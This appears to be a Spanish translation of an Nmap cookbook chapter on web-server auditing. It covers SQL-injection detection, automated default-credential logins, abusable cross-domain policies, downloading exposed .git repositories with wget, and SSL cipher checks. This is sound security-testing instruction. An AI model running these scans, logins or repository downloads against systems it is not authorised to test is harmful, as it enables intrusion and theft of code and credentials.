Las vulnerabilidades de inyección SQL (*SQL injection*) se producen por la falta de sanitización de la entrada del usuario y permiten a los atacantes ejecutar consultas en el **Database Management System** (**DBMS**) que podrían comprometer todo el sistema. Este tipo de vulnerabilidad web está muy extendido y, dado que debe probarse cada variable del script, comprobar la existencia de dichas vulnerabilidades puede resultar una tarea muy tediosa. Afortunadamente, podemos usar Nmap para escanear rápidamente un servidor web en busca de vulnerabilidades de inyección SQL.

Esta receta muestra cómo encontrar vulnerabilidades de inyección SQL en aplicaciones web con Nmap NSE.

### Cómo hacerlo...

Para encontrar vulnerabilidades de inyección SQL en servidores web con Nmap, usa el siguiente comando:

```bash
$ nmap -sV --script http-sql-injection <target>
```

Se mostrarán todos los archivos vulnerables junto con el *payload* utilizado:

```text
PORT STATE SERVICE
80/tcp open     http syn-ack
| http-sql-injection:
|    Possible sqli for queries:
|_   http://xxx/index.php?param=13'%20OR%20sqlspider
```

### Cómo funciona...

El script `http-sql-injection.nse` fue escrito por *Eddie Bell* y *Piotr Olma*. Rastrea un servidor web en busca de formularios y URIs con parámetros e intenta encontrar vulnerabilidades de inyección SQL. El script determina si el servidor es vulnerable insertando consultas SQL que probablemente provoquen un error en la aplicación. Ten en cuenta esta limitación, ya que el script no detectará ninguna vulnerabilidad de inyección SQL ciega (*blind SQL injection*).

Los mensajes de error con los que coincide el script se leen desde un archivo externo ubicado de forma predeterminada en `/nselib/data/http-sql-errors.lst`. Este archivo se tomó del proyecto **fuzzdb** (<https://github.com/fuzzdb-project/fuzzdb>) y los usuarios pueden elegir un archivo alternativo si es necesario.

### Hay más...

El script de detección `http-sql-injection` depende de que los servidores devuelvan cadenas de error específicas. Se puede realizar una prueba más exhaustiva que incluya técnicas como *blind* basada en booleanos (*Boolean-based blind*), *blind* basada en tiempo (*time-based blind*), *blind* basada en errores (*error-based blind*), consultas `UNION` y consultas apiladas (*stacked queries*) con herramientas como **sqlmap**. sqlmap se puede descargar desde <https://github.com/sqlmapproject/sqlmap>.

## Búsqueda de aplicaciones web con credenciales predeterminadas

Las credenciales predeterminadas suelen olvidarse en aplicaciones web y dispositivos como cámaras web, impresoras, sistemas VoIP, sistemas de videoconferencia y otros *appliances*. Existe un práctico script NSE para automatizar el proceso de comprobación de credenciales predeterminadas en la red. Varios productos populares son compatibles, incluidas aplicaciones web como **Apache Tomcat Manager**, **Oracle Administration Console**, **F5 Big IP**, **CitrixNetScaler**, **Cacti**, impresoras e incluso las interfaces de administración web de *routers* domésticos.

Esta receta te muestra cómo probar automáticamente el acceso con credenciales predeterminadas en varias aplicaciones web con Nmap.

### Cómo hacerlo...

Para probar automáticamente el acceso con credenciales predeterminadas en las aplicaciones compatibles, usa el siguiente comando de Nmap:

```bash
$ nmap -sV --script http-default-accounts <target>
```

Los resultados indicarán la aplicación y las credenciales predeterminadas si tiene éxito:

```text
PORT STATE SERVICE REASON
80/tcp     open http syn-ack
|_http-default-accounts:
[Cacti] credentials found ->admin:admin Path:/cacti/
```

### Cómo funciona...

Las opciones `-sV --script http-default-accounts` de Nmap inician el script NSE `http-default-accounts` si se encuentra un servidor web.

Yo desarrollé este script NSE para ahorrar tiempo durante los *pentests* web comprobando automáticamente si los administradores de sistemas olvidaron cambiar alguna contraseña predeterminada en sus sistemas. He incluido algunas huellas (*fingerprints*) para servicios populares, pero este script puede mejorarse significativamente admitiendo más servicios. Si tienes acceso a un servicio configurado habitualmente con acceso mediante credenciales predeterminadas, te animo a enviar nuevas huellas a su base de datos. Recientemente, **nnposter** publicó una gran actualización que mejora este script y su base de datos.

El script detecta aplicaciones web buscando rutas conocidas e iniciando una rutina de inicio de sesión mediante las credenciales predeterminadas predefinidas. Depende de un archivo de huellas ubicado en `/nselib/data/http-default-accounts.nse`. Las entradas son tablas Lua y tienen el siguiente aspecto:

```lua
---
--Sistemas de virtualización
---
table.insert(fingerprints, {
-- Versión 5.0.0
 name = "VMware ESXi",
 category = "virtualization", paths = {
  {path = "/"}
 },
target_check = function (host, port, path, response)
return response.status == 200 and response.body and response.body:find("ID_EESX_Welcome", 1, true)
login_combos = {
{username = "root", password = ""}
},
login_check = function (host, port, path, user, pass)
-- realm="VMware HTTP server" return try_http_basic_login(host, port, url.absolute(path, "folder?dcPath=ha-datacenter"), user, pass, false)
end
})
```

Cada entrada de huella debe tener los siguientes campos:

- `name`: este campo especifica un nombre descriptivo del servicio.
- `category`: este campo especifica una clase necesaria para filtrar sondas.
- `login_combos`: este campo especifica una tabla Lua con las credenciales predeterminadas utilizadas por el servicio.
- `paths`: este campo especifica una tabla Lua con las rutas donde suele encontrarse un servicio.
- `target_check`: este campo especifica una rutina de validación del objetivo (opcional).
- `login_check`: este campo especifica una rutina de inicio de sesión del servicio web.

### Hay más...

Para escaneos menos intrusivos, filtra las sondas por categoría usando el argumento de script `http-default-accounts.category`:

```bash
$ nmap -sV --script http-default-accounts --script-args http-default-accounts.category=routers <target>
```

Las categorías disponibles son las siguientes:

- **Web**: esta categoría gestiona aplicaciones web.
- **Router**: esta categoría gestiona las interfaces de *routers*.
- **VoIP**: esta categoría contiene dispositivos VoIP.
- **Security**: esta categoría gestiona software relacionado con la seguridad.
- **Industrial**: esta categoría gestiona software relacionado con **Industrial Control Systems** (**ICS**).
- **Printer**: esta categoría gestiona dispositivos de impresión.
- **Storage**: esta categoría contiene dispositivos de almacenamiento.
- **Virtualization**: esta categoría gestiona software para virtualización.
- **Console**: esta categoría contiene consolas remotas.

Este script utiliza de forma predeterminada la carpeta raíz como ruta base, pero puedes establecer una distinta usando el argumento `http-default-accounts.basepath`:

```bash
$ nmap -sV --script http-default-accounts --script-args http-default-accounts.basepath=/web/ <target>
```

El archivo de huellas predeterminado se encuentra en `/nselib/data/http-default-accounts-fingerprints.lua`, pero puedes usar un archivo diferente especificando el argumento `http-default-accounts.fingerprintfile`:

```bash
$ nmap -sV --script http-default-accounts --script-args http-default-accounts.fingerprintfile=./more-signatures.txt <target>
```

## Detección de políticas cross-domain inseguras

Es necesario revisar las políticas *cross-domain* y de acceso de clientes en busca de permisos excesivamente permisivos. Las configuraciones inseguras permiten ataques de falsificación de petición en sitios cruzados (*cross-site request forgery*) y podrían aprovecharse para obtener datos sensibles de los servidores web. El script `http-cross-domain-policy` nos ayudará a detectar estas configuraciones inseguras y a comprobar si hay nombres de dominio disponibles para su compra con el fin de abusar de la configuración.

Esta receta muestra cómo detectar políticas *cross-domain* inseguras en servidores web con Nmap.

### Cómo hacerlo...

Usa el siguiente comando de Nmap para comprobar las políticas *cross-domain* de un servidor web:

```bash
$ nmap --script http-cross-domain-policy <target>
```

Si se encuentran los archivos de política de acceso de cliente o *cross-domain*, aparecerá un informe de vulnerabilidad. Se incluirá información adicional para analizar el problema manualmente:

```text
PORT STATE SERVICE    REASON
8080/tcp open    http-proxy syn-ack
| http-cross-domain-policy:
|    VULNERABLE:
|    Cross-domain policy file (crossdomain.xml)
|    State: VULNERABLE
|    A cross-domain policy file specifies the permissions that a web client such as Java, Adobe Flash, Adobe Reader,
|    etc. use to access data across different domains. A client access policy file is similar to cross-domain policy
|    but is used for M$ Silverlight applications. Overly permissive configurations enables Cross-site Request
|    Forgery attacks, and may allow third parties to access sensitive data meant for the user.
|    Check results:
|    /crossdomain.xml:
|    <cross-domain-policy>
|    <allow-access-from domain="*.example.com"/>
|    </cross-domain-policy>
|    /clientaccesspolicy.xml:
|    <?xml version="1.0" encoding="utf8"?>
|    </accesspolicy>
|    <crossdomainaccess>
…
|     </crossdomainaccess>
|    </accesspolicy>
```

### Cómo funciona...

Las opciones `-p80`, `-script` y `http-cross-domain-policy` de Nmap inician el script NSE `http-cross-domain-policy`, que obtiene la política *cross-domain* (`/crossdomain.xml`) y la política de acceso de cliente (`/clientaccess.xml`) y lista los dominios de confianza. Los comodines (*wildcards*) son peligrosos, ya que podrían exponer información de forma involuntaria a los atacantes. Si alguno de los dominios de confianza está disponible para su compra, esto podría abrir la puerta a los atacantes.

El script devolverá resultados cada vez que existan los archivos de política *cross-domain* y de acceso de cliente, pero los resultados deben evaluarse manualmente para decidir si la política representa un riesgo.

### Hay más...

En ocasiones, los desarrolladores permiten el acceso a dominios que no forman parte de los dominios de confianza reales, ya sea por un mal uso del carácter comodín o por errores tipográficos.

#### Búsqueda de dominios de ataque disponibles para su compra

El script `http-cross-domain-policy` busca automáticamente la disponibilidad de los dominios de confianza a partir de las políticas *cross-domain* y de acceso de cliente. Se puede adquirir un dominio de confianza disponible para eludir las restricciones de las políticas *cross-domain* o de acceso de cliente y las relaciones de confianza implícitas. Se puede establecer el argumento de script `http-cross-domain-policy.domain-lookup` para realizar esta consulta automáticamente:

```bash
$ nmap --script http-cross-domain-policy --script-args http-cross-domain-policy.domain-lookup=true <target>
```

## Detección de sistemas de control de código fuente expuestos

Los sistemas de control de código fuente a veces quedan expuestos en servidores web mal configurados. Representan un gran riesgo para las organizaciones, ya que almacenan información sensible como código fuente y, en ocasiones, incluso credenciales.

Esta receta muestra cómo detectar sistemas de control de código fuente expuestos en servidores web con Nmap.

### Cómo hacerlo...

Usa el siguiente comando de Nmap para detectar repositorios `git` expuestos en servidores web:

```bash
$nmap -sV --script http-git <target>
```

Si se encuentra un directorio `.git`, se devolverá información sobre el repositorio:

```text
PORT STATE SERVICE REASON
80/tcp     open http syn-ack
| http-git:
|    127.0.0.1:80/.git/
|    Git repository found!
|    .git/config matched patterns 'passw'
|    Repository description: Unnamed repository; edit this file 'description' to name the...
|    Remotes:
|    http://github.com/someuser/somerepo
|    Project type: Ruby on Rails web application (guessed from
.git/info/exclude)
|    127.0.0.1:80/damagedrepository/.git/
|_   Potential Git repository found (found 2/6 expected files)
```

### Cómo funciona...

Las opciones `-sV --script` y `http-git` de Nmap le indican que inicie el script NSE `http-git` cuando se detecte un servidor web. El script intenta acceder a la carpeta `/.git/` para obtener información, como la descripción del repositorio, los remotos (*remotes*) y el mensaje del último *commit*. Dependiendo del propósito del repositorio, encontraremos distintos tipos de datos almacenados allí. Este problema podría ser crítico según la información almacenada, ya que los atacantes pueden obtener el código fuente de las aplicaciones, información interna sensible como credenciales y mucho más.

### Hay más...

Recuerda que si se encuentra el directorio `.git`, es posible que podamos obtener una copia de trabajo (*checkout*) del proyecto simplemente descargando el directorio, eliminando los archivos adicionales y haciendo *pull* del contenido del repositorio:

```bash
# wget -r http://target/.git/
# find .git -type f -name 'index.htm*' -delete
```

Ahora deberíamos poder trabajar con el proyecto `git` descargado como si siempre hubiera sido nuestro:

```bash
#git status
#git checkout -- .
```

#### Obtención de información de sistemas de control de código fuente Subversion

Los scripts NSE `http-svn-info` y `http-svn-enum` se pueden usar contra servidores web que alojan repositorios Subversion. El script `http-svn-info` se utiliza para obtener información como el último *commit*, de la siguiente manera:

```bash
$ nmap -sV --script http-svn-info <target>
PORT STATE SERVICE REASON
443/tcp open    https syn-ack
| http-svn-info:
|    Path: .
|    URL: https://svn.nmap.org/
|    Relative URL: ^/
|    Repository Root: https://svn.nmap.org
|    Repository UUID: e0a8ed71-7df4-0310-8962-fdc924857419
|    Revision: 34938
|    Node Kind: directory
|    Last Changed Author: yang
|    Last Changed Rev: 34938
|_   Last Changed Date: Sun, 19 Jul 2015 13:49:59 GMT--
```

El script `http-svn-enum` se puede utilizar para enumerar usuarios mediante los registros (*logs*) de *commits* recientes:

```bash
$ nmap -p443 --script http-svn-info <target>
PORT STATE SERVICE REASON
443/tcp open    https syn-ack
| http-svn-enum:
```

![Tabla 5.1 – Salida de enumeración de un repositorio Subversion](assets/table-05-01.jpg)

## Auditoría de la robustez de las cipher suites en servidores SSL

Los ataques SSL son muy populares hoy en día y es muy habitual ver servidores que aceptan métodos de cifrado y compresión inseguros. Podemos usar Nmap para evaluar rápidamente la robustez de las *cipher suites* utilizadas en los servidores de forma automatizada.

Esta receta muestra cómo listar y auditar la robustez de las *cipher suites* admitidas por un servidor HTTPS con Nmap.

### Cómo hacerlo...

Usa el script NSE `ssl-enum-ciphers` para obtener una lista de las *cipher suites* admitidas y su calificación de seguridad:

```bash
$ nmap --script ssl-enum-ciphers -sV <target>
```

Se emitirán advertencias si se detectan configuraciones incorrectas:

```text
| ssl-enum-ciphers:
|   TLSv1.0:
|     ciphers:
|       TLS_RSA_WITH_3DES_EDE_CBC_SHA (rsa 2048) - C
|     compressors:
|       NULL
|     cipher preference: server
|     warnings:
|       64-bit block cipher 3DES vulnerable to SWEET32 attack
|   TLSv1.1:
|     ciphers:
|       TLS_RSA_WITH_3DES_EDE_CBC_SHA (rsa 2048) - C
|     compressors:
|       NULL
|     cipher preference: server
|     warnings:
|       64-bit block cipher 3DES vulnerable to SWEET32 attack
|_  least strength: C
```

### Cómo funciona...

Las opciones `-sV --script` y `ssl-enum-ciphers` de Nmap le indican que lance el script NSE `ssl-enum-ciphers`, que listará todos los cifrados admitidos iterando por una lista mediante conexiones SSLv3/TLS. El script advertirá sobre configuraciones inseguras e incluirá una calificación de seguridad basada en la robustez de los algoritmos.

Los resultados de este script nos proporcionarán rápidamente una lista de configuraciones problemáticas aceptadas por el servidor web.

### Hay más...

Se pueden realizar comprobaciones adicionales contra servidores HTTPS con la ayuda de algunos scripts NSE:

- `ssl-ccs-injection`: comprueba si un servidor es vulnerable a **CCS injection** (CVE-2014-0224).
- `ssl-cert`: obtiene información sobre certificados SSL.
- `ssl-dh-params`: comprueba si un servidor es vulnerable a **Logjam** (CVE-2015-4000).
- `ssl-heartbleed`: comprueba si un servidor es vulnerable a **Heartbleed** (CVE-2014-0160).
- `ssl-poodle`: comprueba si un servidor es vulnerable a **Poodle** (CVE-2014-3566).
- `sslv2-drown`: comprueba si un servidor es vulnerable a **Drown** (CVE-2015-3197, CVE-2016-0703 y CVE-2016-0800).
- `ssl-cert-intaddr`: informa de cualquier dirección IP privada encontrada en el certificado SSL.

Para ejecutar todos los scripts SSL, usa el siguiente comando:

```bash
$nmap -p443 --script ssl* <target>
```

Se mostrará la salida de todos los scripts disponibles si el servicio se ejecuta sobre un canal SSL/TLS. Este script también puede ayudarnos a solucionar problemas de conexiones SSL mediante los distintos scripts disponibles.

---

[← Capítulo 4](04%20-%20Cap%C3%ADtulo%204%20-%20Tareas%20de%20reconocimiento.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 6 →](06%20-%20Cap%C3%ADtulo%206%20-%20Escaneo%20de%20bases%20de%20datos.md)